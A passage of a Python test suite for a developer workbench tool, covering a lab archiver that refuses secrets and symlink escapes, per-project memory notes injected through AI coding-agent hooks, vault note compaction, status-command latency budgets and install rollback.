19/75/167\n");(lab_src/"boards").mkdir();(lab_src/"boards"/"07-crossing.png").write_bytes(b"\x89PNG\r\n\x1a\nboard07");(lab_src/"target"/"debug").mkdir(parents=True);(lab_src/"target"/"debug"/"huge.rlib").write_bytes(b"X"*4096);(lab_src/".venv"/"bin").mkdir(parents=True);(lab_src/".venv"/"bin"/"python").write_text("venv");(lab_src/"__pycache__").mkdir();(lab_src/"__pycache__"/"x.pyc").write_bytes(b"pyc");(lab_src/"raw.exr").write_bytes(b"EXR_FLOAT_BUFFER");(lab_src/"depth.npy").write_bytes(b"NUMPY_ARRAY");(lab_src/"scene.blend1").write_bytes(b"BLEND_BACKUP");(lab_src/"scratch.tmp").write_bytes(b"TMP");vault_plans=tmp_path/"vault/Plans";outside_dst=tmp_path/"outside-vault";vault_dst=vault_plans/"2026-12-26-ashbreak-lab";r_out=_run_t([arch_bin,str(lab_src),str(outside_dst)],env);assert r_out.returncode!=0 and not outside_dst.exists();dot_env=lab_src/".env";dot_env.write_text("FOO=bar\n");r_dot=_run_t([arch_bin,str(lab_src),str(vault_dst)],env);assert r_dot.returncode!=0 and not vault_dst.exists();dot_env.unlink();bad_sym=lab_src/"boards"/"escape.png";bad_sym.symlink_to(lab_src/"ProductionSpec.md");r_sym_lab=_run_t([arch_bin,str(lab_src),str(vault_dst)],env);assert r_sym_lab.returncode!=0 and not vault_dst.exists();bad_sym.unlink();fifo_p=lab_src/"pipe.fifo";os.mkfifo(fifo_p);r_fifo=_run_t([arch_bin,str(lab_src),str(vault_dst)],env);assert r_fifo.returncode!=0 and not vault_dst.exists();fifo_p.unlink();cfg_secret=lab_src/"lab_config.json";cfg_secret.write_text(json.dumps({"token":"ghp_"+"Z"*30}));r_sec=_run_t([arch_bin,str(lab_src),str(vault_dst)],env)
 assert r_sec.returncode==3 and not vault_dst.exists();cfg_secret.unlink();r_dry=_run_t([arch_bin,str(lab_src),str(vault_dst),"--dry-run"],env);assert r_dry.returncode==0 and not vault_dst.exists();r_arch=_run_t([arch_bin,str(lab_src),str(vault_dst)],env);assert r_arch.returncode==0,r_arch.stdout+r_arch.stderr;assert(vault_dst/"ProductionSpec.md").is_file();assert(vault_dst/"boards"/"07-crossing.png").is_file();assert not(vault_dst/"target").exists();assert not(vault_dst/".venv").exists();assert not(vault_dst/"raw.exr").exists();assert not(vault_dst/"depth.npy").exists();manifest_doc=json.loads((vault_dst/"ARCHIVE_MANIFEST.json").read_text());assert "ProductionSpec.md" in manifest_doc["files"];assert "boards/07-crossing.png" in manifest_doc["files"];r_no_ow=_run_t([arch_bin,str(lab_src),str(vault_dst)],env);assert r_no_ow.returncode!=0;(lab_src/"Measurements.md").write_text("Mean error 2.01/255\n");r_ow=_run_t([arch_bin,str(lab_src),str(vault_dst),"--overwrite"],env);assert r_ow.returncode==0,r_ow.stdout+r_ow.stderr;assert(vault_dst/"Measurements.md").is_file()
def test_w5_canonical_project_scoped_memory_import_and_dual_harness_hooks(tmp_path:Path):
 import datetime;import statistics;import time;env=_env(tmp_path);iso_codex=tmp_path/".codex";env["CODEX_HOME"]=str(iso_codex);_inst_ok(env);wbmem_bin=_lbin(tmp_path,"wb-memory");wbs_bin=_lbin(tmp_path,"wb-status");stale_bin=_lbin(tmp_path,"memory-stale");hook_py=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"memory-inject.py");assert Path(wbmem_bin).is_file(),"bin/wb-memory not installed";canonical_mem=tmp_path/".local/share/factorio-workbench"/"memory";r_st0=_run_t([wbs_bin],env);assert r_st0.returncode==0;assert ".claude" not in r_st0.stdout;assert str(canonical_mem)in r_st0.stdout or "memory" in r_st0.stdout;agy_hooks=json.loads((tmp_path/".gemini"/"config"/"hooks.json").read_text());assert agy_hooks["factorio-workbench-memory-prompt"]["PreInvocation"][0]["command"].endswith("memory-inject.py");assert agy_hooks["factorio-workbench-memory-shell"]["PreToolUse"][0]["matcher"]=="run_command";cdx_hooks=json.loads((iso_codex/"hooks.json").read_text());assert any("WB_HOOK_ADAPTER=codex" in h["command"]and h["command"].endswith("memory-inject.py")for g in cdx_hooks["hooks"]["UserPromptSubmit"]for h in g["hooks"]);assert any(g.get("matcher")=="Bash" and any("memory-inject.py" in h["command"]for h in g["hooks"])for g in cdx_hooks["hooks"]["PreToolUse"]);repo_a=tmp_path/"code"/"skyfoundry";repo_b=tmp_path/"code"/"factorio-mod";unrecognized_dir=tmp_path/"unrecognized-scratch";unrecognized_dir.mkdir(parents=True)
 for rp in(repo_a,repo_b):rp.mkdir(parents=True);_run_ok(["git","-C",str(rp),"init","-q","-b","main"],env);_run_ok(["git","-C",str(rp),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(rp),"config","user.name","T"],env);(rp/"README.md").write_text("# p\n");_run_ok(["git","-C",str(rp),"add","."],env);_run_ok(["git","-C",str(rp),"commit","-q","-m","init"],env)
 wt_a=tmp_path/"orca-wt"/"skyfoundry-slice";wt_a.parent.mkdir(parents=True);_run_ok(["git","-C",str(repo_a),"worktree","add","-q","-b","feat/slice",str(wt_a),"main"],env);r_bad_add=subprocess.run([wbmem_bin,"add","Orphan note","--tags","shader,pipeline"],cwd=str(unrecognized_dir),env=env,capture_output=True,text=True,);assert r_bad_add.returncode!=0;r_add_a=subprocess.run([wbmem_bin,"add","Skyfoundry shader pipeline rule","--tags","shader,pipeline,ash","--triggers",r"cargo\s+run.*--smoke","--body","SKYFOUNDRY_SECRET_RULE_ALPHA: clamp pre-AgX match.wgsl luma."],cwd=str(repo_a),env=env,capture_output=True,text=True,);assert r_add_a.returncode==0,r_add_a.stdout+r_add_a.stderr;r_add_b=subprocess.run([wbmem_bin,"add","Factorio shader pipeline rule","--tags","shader,pipeline,ash","--triggers",r"factorio-run\s+blender","--body","FACTORIO_SECRET_RULE_BETA: use 45-deg ortho sprite bounces."],cwd=str(repo_b),env=env,capture_output=True,text=True,);assert r_add_b.returncode==0,r_add_b.stdout+r_add_b.stderr;r_add_g=subprocess.run([wbmem_bin,"add","Global Linux shader pipeline rule","--tags","shader,pipeline","--global","--body","GLOBAL_RULE_GAMMA: never commit API keys."],cwd=str(unrecognized_dir),env=env,capture_output=True,text=True,);assert r_add_g.returncode==0,r_add_g.stdout+r_add_g.stderr;assert not list((tmp_path/"vault").rglob("*.sqlite"));r_stale=_run_t([stale_bin],env);assert r_stale.returncode==0 and "unlinked memory file" not in r_stale.stdout,r_stale.stdout;agy_env=dict(env,WB_HOOK_ADAPTER="antigravity");agy_prompt_in=json.dumps({"hookEventName":"PreInvocation","conversationId":"agy-conv-1","cwd":str(wt_a),"lastUserInput":"tune shader pipeline ash luma in engine",});r_agy_p=subprocess.run([hook_py],input=agy_prompt_in,env=agy_env,capture_output=True,text=True);assert r_agy_p.returncode==0 and r_agy_p.stdout.strip();agy_p_doc=json.loads(r_agy_p.stdout);agy_msg=agy_p_doc["injectSteps"][0]["systemMessage"]["systemMessage"];assert "SKYFOUNDRY_SECRET_RULE_ALPHA" in agy_msg;assert "GLOBAL_RULE_GAMMA" in agy_msg;assert "FACTORIO_SECRET_RULE_BETA" not in agy_msg;agy_tool_in=json.dumps({"hookEventName":"PreToolUse","conversationId":"agy-conv-2","cwd":str(wt_a),"toolCall":{"name":"run_command","args":{"CommandLine":"cargo run --release -- --smoke"}},});r_agy_t=subprocess.run([hook_py],input=agy_tool_in,env=agy_env,capture_output=True,text=True);assert r_agy_t.returncode==0 and r_agy_t.stdout.strip();agy_t_doc=json.loads(r_agy_t.stdout);assert agy_t_doc["decision"]=="allow";assert "SKYFOUNDRY_SECRET_RULE_ALPHA" in agy_t_doc["reason"];assert "FACTORIO_SECRET_RULE_BETA" not in agy_t_doc["reason"];cdx_env=dict(env,WB_HOOK_ADAPTER="codex");cdx_prompt_in=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":"cdx-sess-1","cwd":str(repo_b),"prompt":"tune shader pipeline ash luma in sprites",});r_cdx_p=subprocess.run([hook_py],input=cdx_prompt_in,env=cdx_env,capture_output=True,text=True);assert r_cdx_p.returncode==0 and r_cdx_p.stdout.strip();cdx_p_doc=json.loads(r_cdx_p.stdout);cdx_msg=cdx_p_doc["hookSpecificOutput"]["additionalContext"];assert cdx_p_doc["hookSpecificOutput"]["hookEventName"]=="UserPromptSubmit"
 assert "FACTORIO_SECRET_RULE_BETA" in cdx_msg;assert "GLOBAL_RULE_GAMMA" in cdx_msg;assert "SKYFOUNDRY_SECRET_RULE_ALPHA" not in cdx_msg;cdx_tool_in=json.dumps({"hook_event_name":"PreToolUse","session_id":"cdx-sess-2","cwd":str(repo_b),"tool_name":"Bash","tool_input":{"command":"factorio-run blender -b -P render.py"},});r_cdx_t=subprocess.run([hook_py],input=cdx_tool_in,env=cdx_env,capture_output=True,text=True);assert r_cdx_t.returncode==0 and r_cdx_t.stdout.strip();cdx_t_doc=json.loads(r_cdx_t.stdout);assert cdx_t_doc["hookSpecificOutput"]["hookEventName"]=="PreToolUse";assert "FACTORIO_SECRET_RULE_BETA" in cdx_t_doc["hookSpecificOutput"]["additionalContext"];assert "SKYFOUNDRY_SECRET_RULE_ALPHA" not in cdx_t_doc["hookSpecificOutput"]["additionalContext"];unrec_in=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":"cdx-unrec","cwd":str(unrecognized_dir),"prompt":"tune shader pipeline ash luma",});r_unrec=subprocess.run([hook_py],input=unrec_in,env=cdx_env,capture_output=True,text=True);assert r_unrec.returncode==0 and r_unrec.stdout=="";sandbox_in=json.dumps({"hook_event_name":"UserPromptSubmit","session_id":"cdx-sbx","cwd":str(repo_a),"prompt":"tune shader pipeline ash luma",});r_sbx=subprocess.run([hook_py],input=sandbox_in,env=dict(cdx_env,WB_REVIEW_SANDBOX="1"),capture_output=True,text=True,);assert r_sbx.returncode==0 and r_sbx.stdout==""
 def _claude_slug(p:Path)->str:import re as _re;return _re.sub(r"[^A-Za-z0-9]","-",str(p.resolve()))
 claude_projects=tmp_path/".claude"/"projects";leg_a=claude_projects/_claude_slug(repo_a)/"memory";leg_b=claude_projects/_claude_slug(repo_b)/"memory";leg_private=claude_projects/_claude_slug(tmp_path/"private-taxes")/"memory"
 for ld in(leg_a,leg_b,leg_private):ld.mkdir(parents=True)
 (leg_a.parent/"s.jsonl").write_text(json.dumps({"cwd":str(repo_a.resolve())})+"\n");(leg_b.parent/"s.jsonl").write_text(json.dumps({"cwd":str(repo_b.resolve())})+"\n");(leg_private.parent/"s.jsonl").write_text(json.dumps({"cwd":str((tmp_path/"private-taxes").resolve())})+"\n");(leg_a/"feedback_collision.md").write_text("---\nname: Legacy A note\ndescription: A legacy\ntype: feedback\n---\nLEGACY_FROM_SKYFOUNDRY\n",encoding="utf-8",);(leg_b/"feedback_collision.md").write_text("---\nname: Legacy B note\ndescription: B legacy\ntype: feedback\n---\nLEGACY_FROM_FACTORIO_MOD\n",encoding="utf-8",);(leg_private/"secret_tax.md").write_text("---\nname: Private taxes\ntype: user\n---\nNEVER_IMPORT_OUTSIDE_CODE_DIR\n",encoding="utf-8",);before_files=sorted(p.name for p in canonical_mem.glob("*.md"));r_prev=_run_t([wbmem_bin,"import","--preview"],env);assert r_prev.returncode==0,r_prev.stdout+r_prev.stderr;assert "feedback_collision" in r_prev.stdout;assert "secret_tax" not in r_prev.stdout;assert sorted(p.name for p in canonical_mem.glob("*.md"))==before_files,"--preview must not write files";r_app=_run_t([wbmem_bin,"import","--apply"],env);assert r_app.returncode==0,r_app.stdout+r_app.stderr;assert(leg_a/"feedback_collision.md").is_file();assert(leg_b/"feedback_collision.md").is_file();all_imported_text="\n".join(p.read_text()for p in canonical_mem.glob("*.md"));assert "LEGACY_FROM_SKYFOUNDRY" in all_imported_text;assert "LEGACY_FROM_FACTORIO_MOD" in all_imported_text;assert "NEVER_IMPORT_OUTSIDE_CODE_DIR" not in all_imported_text;sys.path.insert(0,str(REPO/"lib"));import importlib;import wbconf as repo_wbconf;import wbmemory as repo_wbmemory;importlib.reload(repo_wbconf);importlib.reload(repo_wbmemory);mem_hook_mod=_load_script("mem_inject_bench",REPO/"hooks"/"memory-inject.py");bench_state=tmp_path/"bench-mem-state";bench_state.mkdir();bench_cfg=dict(repo_wbconf.DEFAULTS,name="User");old_mem_env=os.environ.get("FACTORIO_WB_MEMORY_DIR");os.environ["FACTORIO_WB_MEMORY_DIR"]=str(canonical_mem)
 try:
  now_dt=datetime.datetime(2026,12,26,20,0,0);t_cold0=time.perf_counter();cold_res=mem_hook_mod.decide({"event":"prompt","session_id":"cold-0","cwd":str(repo_a),"prompt":"tune shader pipeline ash luma"},bench_cfg,str(bench_state),now_dt,);cold_ms=(time.perf_counter()-t_cold0)*1000.0;assert cold_res is not None and "SKYFOUNDRY_SECRET_RULE_ALPHA" in cold_res["context"];warm_samples=[]
  for idx in range(15):t0=time.perf_counter();wres=mem_hook_mod.decide({"event":"prompt","session_id":f"warm-{idx}","cwd":str(wt_a),"prompt":"tune shader pipeline ash luma"},bench_cfg,str(bench_state),now_dt,);warm_samples.append((time.perf_counter()-t0)*1000.0);assert wres is not None
  warm_p50=statistics.median(warm_samples);assert warm_p50<=10.0,f"warm memory query p50={warm_p50:.2f}ms (> 10.0ms; cold={cold_ms:.2f}ms)"
 finally:
  if old_mem_env is None:os.environ.pop("FACTORIO_WB_MEMORY_DIR",None)
  else:os.environ["FACTORIO_WB_MEMORY_DIR"]=old_mem_env
def test_w6_vault_compact_fences_ambiguity_crash_safety_and_bloat_warnings(tmp_path:Path):
 env=_env(tmp_path);_inst_ok(env);vc_bin=_lbin(tmp_path,"vault-compact");vr_bin=_lbin(tmp_path,"vault-recall");wbs_bin=_lbin(tmp_path,"wb-status");assert Path(vc_bin).is_file(),"bin/vault-compact not installed";projects_dir=tmp_path/"vault/Projects";projects_dir.mkdir(parents=True,exist_ok=True);newest_b1=NL.join(["- **2026-12-26 | START HERE - ROUND 33 ASH BREAK SLICE:**","  - Verify one-bay parity gate.","  ```markdown","  ## Fake Heading Inside Backtick Fence","  - **2020-01-01 | Fake older bullet inside fence**","  ```",]);newest_b2=NL.join(["- **2026-12-26 | PLAYTEST #6 CHECKPOINTS:**","  - Exported cp1..cp5 checkpoints.","  ~~~md","  ## Next session (start here)","  ### 2019-05-05 Fake subheading inside tilde fence","  ~~~",]);older_blocks=[]
 for day in("2026-12-25","2026-12-24","2026-12-23","2026-12-22","2026-12-21","2026-12-20"):pad_lines=[f"  - Round detail line {i} for {day}: "+("x"*180)for i in range(95)];older_blocks.append(f"- **{day} | Archived Round Summary ({day}):**"+NL+NL.join(pad_lines))
 custom_tail=NL.join(["## Concept Summary","","3-story vertical contraption factory over volcanic cloud sea.","","## Unrecognized Custom Studio Notes","","```rust","## Not a markdown heading inside rust fence","fn keep_exact() {}","```","- Every single byte of this custom section must survive compaction untouched.","",]);full_118k=NL.join(["# Skygame","","**Status (2026-12-26):** Round 32 certified green.","","## Next session (start here)","",newest_b1,"",newest_b2,"",(NL+NL).join(older_blocks),"",custom_tail,]);topic_file=projects_dir/"Skygame.md";hist_file=projects_dir/"Skygame - History.md";topic_file.write_text(full_118k);assert topic_file.stat().st_size>110_000;r_st_warn=_run_t([wbs_bin],env);assert r_st_warn.returncode==0 and "vault-compact" in r_st_warn.stdout and "Skygame" in r_st_warn.stdout;r_vr_warn=_run_t([vr_bin,"Skygame","--today","2026-12-26"],env);assert r_vr_warn.returncode==0 and "vault-compact" in r_vr_warn.stdout;r_dry=_run_t([vc_bin,"Skygame","--dry-run"],env);assert r_dry.returncode==0,r_dry.stdout+r_dry.stderr;assert topic_file.read_text()==full_118k;assert not hist_file.exists();r_cmp=_run_t([vc_bin,"Skygame"],env);assert r_cmp.returncode==0,r_cmp.stdout+r_cmp.stderr;assert(projects_dir/".vault-compact.lock").is_file();compacted_text=topic_file.read_text();assert len(compacted_text.encode("utf-8"))<15_000;assert newest_b1 in compacted_text;assert newest_b2 in compacted_text;assert custom_tail.strip()in compacted_text
 for day in("2026-12-25","2026-12-20"):assert f"Archived Round Summary ({day})" not in compacted_text;assert f"Archived Round Summary ({day})" in hist_file.read_text()
 hist_snap=hist_file.read_text();r_idem=_run_t([vc_bin,"Skygame"],env);assert r_idem.returncode==0;assert topic_file.read_text()==compacted_text;assert hist_file.read_text()==hist_snap;sub_topic=projects_dir/"SubheadProj.md";sub_topic.write_text(NL.join(["# SubheadProj","","## Next session (start here)","","### 2026-12-26 Latest milestone","- Active item.","","### 2026-12-20 Older milestone","- Archived subheading item.","","## Architecture","Preserved tail.","",]),encoding="utf-8",);r_sub=_run_t([vc_bin,"SubheadProj"],env);assert r_sub.returncode==0,r_sub.stdout+r_sub.stderr;assert "2026-12-26 Latest milestone" in sub_topic.read_text();assert "2026-12-20 Older milestone" not in sub_topic.read_text();assert "2026-12-20 Older milestone" in(projects_dir/"SubheadProj - History.md").read_text()
 ambig_cases=[NL.join(["# Dup","## Next session (start here)","- **2026-12-26 | A**","## Concept","Text","## Next session (start here) (2026-12-22)","- **2026-12-22 | B**","",]),NL.join(["# BadOrder","## Next session (start here)","- **2026-12-20 | Older first**","- **2026-12-26 | Newer second**","",]),NL.join(["# UndatedMix","## Next session (start here)","- **2026-12-26 | Dated**","- **Round 27 Visual Proof Suite (no leading ISO date)**","",]),NL.join(["# UnclosedFence","## Next session (start here)","- **2026-12-26 | Latest**","  ```python","  x = 1","- **2026-12-20 | Older**","",]),]
 for idx,bad_md in enumerate(ambig_cases):af=projects_dir/f"Ambig{idx}.md";af.write_text(bad_md);ra=_run_t([vc_bin,f"Ambig{idx}"],env);assert ra.returncode!=0,f"case {idx} should have failed on ambiguity";assert af.read_text()==bad_md;assert not(projects_dir/f"Ambig{idx} - History.md").exists()
 sys.path.insert(0,str(REPO/"lib"));import importlib;import wbvault;importlib.reload(wbvault);crash_topic=projects_dir/"CrashTest.md";crash_hist=projects_dir/"CrashTest - History.md";crash_orig=NL.join(["# CrashTest","## Next session (start here)","- **2026-12-26 | Keep me**","- **2026-12-21 | Archive me once**","## Notes","Keep notes.","",]);crash_topic.write_text(crash_orig)
 def _concurrent_mutator():crash_topic.write_text(crash_orig+"\nConcurrent user line!\n")
 rc_conc,msg_conc=wbvault.compact_project(str(tmp_path/"vault"),"CrashTest",dry_run=False,_before_write_hook=_concurrent_mutator,);assert rc_conc!=0 and "changed" in msg_conc.lower();assert "Concurrent user line!" in crash_topic.read_text();assert not crash_hist.exists();crash_topic.write_text(crash_orig)
 def _boom_after_history():raise RuntimeError("simulated power loss after History.md replace")
 try:wbvault.compact_project(str(tmp_path/"vault"),"CrashTest",dry_run=False,_after_history_write_hook=_boom_after_history,);raise AssertionError("expected RuntimeError from crash hook")
 except RuntimeError:pass
 assert crash_hist.is_file()and "Archive me once" in crash_hist.read_text();assert crash_topic.read_text()==crash_orig;rc_rec,_=wbvault.compact_project(str(tmp_path/"vault"),"CrashTest",dry_run=False);assert rc_rec==0;assert crash_hist.read_text().count("Archive me once")==1;assert "Archive me once" not in crash_topic.read_text();assert "Keep me" in crash_topic.read_text()
def test_w7_fast_bounded_wb_status_tree_cache_and_deep_mode(tmp_path:Path):
 import hashlib;import statistics;import time;env=_env(tmp_path);fake_tmp=tmp_path/"host-tmp";fake_tmp.mkdir();env["WB_TMP_DIR"]=str(fake_tmp);_inst_ok(env);wbs_bin=_lbin(tmp_path,"wb-status");wt_bin=_lbin(tmp_path,"wt")
 def _mk_repo_with_origin(name:str)->tuple[Path,Path]:bare=tmp_path/"remotes"/f"{name}.git";repo=tmp_path/"code"/name;bare.parent.mkdir(parents=True,exist_ok=True);repo.mkdir(parents=True,exist_ok=True);_run_ok(["git","init","-q","--bare","-b","main",str(bare)],env);_run_ok(["git","-C",str(repo),"init","-q","-b","main"],env);_run_ok(["git","-C",str(repo),"config","user.email","t@example.com"],env);_run_ok(["git","-C",str(repo),"config","user.name","T"],env);_run_ok(["git","-C",str(repo),"remote","add","origin",str(bare)],env);(repo/"src.rs").write_text("pub fn ok() {}\n");_run_ok(["git","-C",str(repo),"add","."],env);_run_ok(["git","-C",str(repo),"commit","-q","-m","init"],env);subprocess.run(["git","-C",str(repo),"push","-q","-u","origin","main"],env=dict(env,REVIEW_SKIP="seed"),check=True,);_run_ok(["git","-C",str(repo),"fetch","-q","origin"],env);return repo,bare
 repos={}
 for nm in("repo-ahead","repo-gap","repo-clean-1","repo-clean-2","repo-clean-3","repo-clean-4"):repos[nm],_=_mk_repo_with_origin(nm)
 ra=repos["repo-ahead"];(ra/"src.rs").write_text("pub fn ok() { /* unpushed */ }\n");_run_ok(["git","-C",str(ra),"add","src.rs"],env);_run_ok(["git","-C",str(ra),"commit","-q","-m","local ahead commit"],env);rg=repos["repo-gap"];(rg/".gitignore").write_text("*.glb\n");glb_data=b"glTF_VALID_PAYLOAD_V1";glb_sha=hashlib.sha256(glb_data).hexdigest();(rg/"ramp.glb").write_bytes(glb_data);(rg/"SHA256SUMS.pinned").write_text(f"{glb_sha}  ramp.glb\n");_run_ok(["git","-C",str(rg),"add",".gitignore","SHA256SUMS.pinned"],env);_run_ok(["git","-C",str(rg),"commit","-q","-m","manifest gap"],env);rc1=repos["repo-clean-1"];(rc1/"mesh.bin").write_bytes(glb_data);(rc1/"SHA256SUMS.pinned").write_text(f"{glb_sha}  mesh.bin\n");_run_ok(["git","-C",str(rc1),"add","mesh.bin","SHA256SUMS.pinned"],env);_run_ok(["git","-C",str(rc1),"commit","-q","-m","valid manifest"],env);subprocess.run(["git","-C",str(rc1),"push","-q","origin","main"],env=dict(env,REVIEW_SKIP="seed"),check=True,);wt_unmerged=Path(subprocess.run([wt_bin,"create",str(rc1),"wt-unmerged"],env=env,capture_output=True,text=True,check=True).stdout.strip());(wt_unmerged/"src.rs").write_text("pub fn feat() {}\n");_run_ok(["git","-C",str(wt_unmerged),"add","src.rs"],env);_run_ok(["git","-C",str(wt_unmerged),"commit","-q","-m","unmerged feat"],env);wt_dirty=Path(subprocess.run([wt_bin,"create",str(rc1),"wt-dirty"],env=env,capture_output=True,text=True,check=True).stdout.strip());(wt_dirty/"src.rs").write_text("pub fn dirty_tracked() {}\n");wt_detached=Path(subprocess.run([wt_bin,"create",str(rc1),"wt-detached"],env=env,capture_output=True,text=True,check=True).stdout.strip());_run_ok(["git","-C",str(wt_detached),"checkout","-q","--detach","HEAD"],env);_wt_shared=Path(subprocess.run([wt_bin,"create",str(rc1),"wt-shared"],env=env,capture_output=True,text=True,check=True).stdout.strip());t_cold0=time.perf_counter();r_cold=_run_t([wbs_bin],env);cold_ms=(time.perf_counter()-t_cold0)*1000.0;assert r_cold.returncode==0 and cold_ms<=1500.0,(cold_ms,r_cold.stderr);out_cold=r_cold.stdout;cold_lines=out_cold.splitlines();ln_ahead=next((ln for ln in cold_lines if "repo-ahead" in ln),"");ln_gap=next((ln for ln in cold_lines if "repo-gap" in ln),"");ln_wt_unm=next((ln for ln in cold_lines if "wt-unmerged" in ln),"");ln_wt_drt=next((ln for ln in cold_lines if "wt-dirty" in ln),"");ln_wt_det=next((ln for ln in cold_lines if "wt-detached" in ln),"");assert "+1 ahead of origin/main" in ln_ahead and "fetched" in ln_ahead and "needs cross-review" in ln_ahead,ln_ahead;assert "MANIFEST GAP:" in ln_gap,ln_gap;assert "[unmerged]" in ln_wt_unm and "[+1, needs cross-review]" in ln_wt_unm,ln_wt_unm;assert "[1 dirty" in ln_wt_drt,ln_wt_drt;assert "[detached]" in ln_wt_det,ln_wt_det;real_git=REAL_GIT;git_wrap_dir=tmp_path/"git-wrap";git_wrap_dir.mkdir();ls_tree_log=tmp_path/"ls-tree-calls.log";_stub(git_wrap_dir/"git",NL.join(["#!/bin/sh","case \"$*\" in",f"  *ls-tree*) echo \"$*\" >> {str(ls_tree_log)!r} ;;","esac",f"exec {real_git!r} \"$@\"","",]),)
 wrap_env=dict(env,PATH=f"{git_wrap_dir}:{env['PATH']}");r_warm_check=_run_t([wbs_bin],wrap_env);assert r_warm_check.returncode==0;assert not ls_tree_log.exists(),f"warm wb-status unexpectedly called git ls-tree: {ls_tree_log.read_text()}";assert "[deferred" not in r_warm_check.stdout,r_warm_check.stdout
 for req_tok in("repo-ahead","repo-gap","wt-unmerged","wt-dirty","wt-detached"):assert req_tok in r_warm_check.stdout,(req_tok,r_warm_check.stdout)
 wall_ms_samples=[]
 for _ in range(5):t0=time.perf_counter();rb=_run_t([wbs_bin],env);wall_ms_samples.append((time.perf_counter()-t0)*1000.0);assert rb.returncode==0 and "[deferred" not in rb.stdout and "repo-gap" in rb.stdout
 p50_ms=statistics.median(wall_ms_samples);w7_budget=600.0 if os.environ.get("WB_CI_RELAXED_PERF")=="1" else 150.0;assert p50_ms<=w7_budget,f"default wb-status p50={p50_ms:.1f}ms exceeded {w7_budget}ms budget (samples={wall_ms_samples})";r_def=subprocess.run([wbs_bin],env=dict(env,WB_STATUS_BUDGET_MS="0"),capture_output=True,text=True,);assert r_def.returncode==0 and "[deferred: use --deep]" in r_def.stdout;(rc1/"mesh.bin").write_bytes(b"CORRUPTED_ON_DISK_BYTES");unarchived_lab=fake_tmp/"skyfoundry-ash-lab-v3";unarchived_lab.mkdir()
 with open(unarchived_lab/"bake.png","wb")as f:f.write(b"\x89PNG\r\n\x1a\n"+(b"\x00"*(11*1024*1024)))
 sym_lab=fake_tmp/"symlink-evil-lab";sym_lab.symlink_to(unarchived_lab);r_no_deep=_run_t([wbs_bin],env);assert "skyfoundry-ash-lab-v3" not in r_no_deep.stdout;r_deep=_run_t([wbs_bin,"--deep"],env);assert r_deep.returncode==0,r_deep.stderr;assert "mesh.bin" in r_deep.stdout and "sha-256" in r_deep.stdout.lower();assert "skyfoundry-ash-lab-v3" in r_deep.stdout;assert "symlink-evil-lab" not in r_deep.stdout
def test_hook_fastpath_latency_budgets_and_full_inventory_install_rollback(tmp_path:Path):
 import statistics;import time;sh_exe="/bin/dash" if os.path.isfile("/bin/dash")else "/bin/sh";payloads=[json.dumps({"tool_name":"Bash","tool_input":{"command":"git status --short && ls -la src"}}),json.dumps({"tool_name":"Bash","tool_input":{"command":"pytest -q tests/test_sim.py"}}),json.dumps({"tool_name":"Bash","tool_input":{"command":"rg -n 'AdapterInfo' crates/ && git diff --stat"}}),json.dumps({"hookEventName":"PreToolUse","toolCall":{"name":"run_command","args":{"CommandLine":"python3 -m unittest && echo ok"}}}),]
 for hook_name in("wait-guard.sh","review-gate.sh","helper-hint.sh"):
  hook_path=str(REPO/"hooks"/hook_name);subprocess.run([sh_exe,hook_path],input=payloads[0],capture_output=True,text=True,check=True);samples_ms=[]
  for i in range(25):pl=payloads[i%len(payloads)];t0=time.perf_counter();r=subprocess.run([sh_exe,hook_path],input=pl,capture_output=True,text=True);samples_ms.append((time.perf_counter()-t0)*1000.0);assert r.returncode==0 and r.stdout==""
  s_sorted=sorted(samples_ms);p50=statistics.median(s_sorted);p95=s_sorted[min(len(s_sorted)-1,int(0.95*len(s_sorted)))];p50_cap=15.0 if os.environ.get("WB_CI_RELAXED_PERF")=="1" else 2.5;p95_cap=30.0 if os.environ.get("WB_CI_RELAXED_PERF")=="1" else 5.0;assert p50<=p50_cap,f"{hook_name} p50={p50:.2f}ms > {p50_cap}ms (samples={s_sorted})";assert p95<=p95_cap,f"{hook_name} p95={p95:.2f}ms > {p95_cap}ms (samples={s_sorted})"
 env=_env(tmp_path);iso_codex=tmp_path/".codex";env["CODEX_HOME"]=str(iso_codex);(tmp_path/".local/bin").mkdir(parents=True);old_cr=tmp_path/".local/bin"/"cross-review";old_cr.write_text("#!/bin/sh\necho 'OLD_V0_CROSS_REVIEW'\n");old_cr.chmod(0o755);absent_before=tmp_path/".local/bin"/"wb-run";assert not absent_before.exists();ext_skill_target=tmp_path/"external-skill-src";ext_skill_target.mkdir();(ext_skill_target/"SKILL.md").write_text("# Custom user symlinked cross-review skill\n");(tmp_path/".agents"/"skills").mkdir(parents=True);skill_link=tmp_path/".agents"/"skills"/"cross-review";skill_link.symlink_to(ext_skill_target);(tmp_path/".gemini"/"config").mkdir(parents=True);(tmp_path/".gemini"/"GEMINI.md").write_text("# Pre-existing Gemini notes\n");(tmp_path/".gemini"/"config"/"hooks.json").write_text('{"user-hook":{"Stop":[{"command":"echo keep"}]}}\n');iso_codex.mkdir(parents=True);(iso_codex/"AGENTS.md").write_text("# Pre-existing Codex notes\n")
 def _assert_pre_install_state_intact():
  assert old_cr.read_text()=="#!/bin/sh\necho 'OLD_V0_CROSS_REVIEW'\n";assert not absent_before.exists(),"newly installed binary was not rolled back";assert skill_link.is_symlink()and os.readlink(skill_link)==str(ext_skill_target);assert(tmp_path/".gemini"/"GEMINI.md").read_text()=="# Pre-existing Gemini notes\n";assert json.loads((tmp_path/".gemini"/"config"/"hooks.json").read_text())=={"user-hook":{"Stop":[{"command":"echo keep"}]}};assert(iso_codex/"AGENTS.md").read_text()=="# Pre-existing Codex notes\n";assert not(iso_codex/"hooks.json").exists()
 r_mid=subprocess.run([str(REPO/"install.sh"),"--check-after"],env=dict(env,WB_SIMULATE_INSTALL_FAIL="mid"),capture_output=True,text=True,);assert r_mid.returncode!=0 and "rolling back" in r_mid.stderr.lower();_assert_pre_install_state_intact();r_chk_fail=subprocess.run([str(REPO/"install.sh"),"--check-after"],env=dict(env,WB_SIMULATE_CHECK_FAIL="1"),capture_output=True,text=True,);assert r_chk_fail.returncode!=0 and "rolling back" in r_chk_fail.stderr.lower();_assert_pre_install_state_intact();r_good=subprocess.run([str(REPO/"install.sh"),"--check-after"],env=env,capture_output=True,text=True,);assert r_good.returncode==0,r_good.stdout+r_good.stderr;assert absent_before.is_file()
def test_round1_codex_review_regressions(tmp_path:Path):
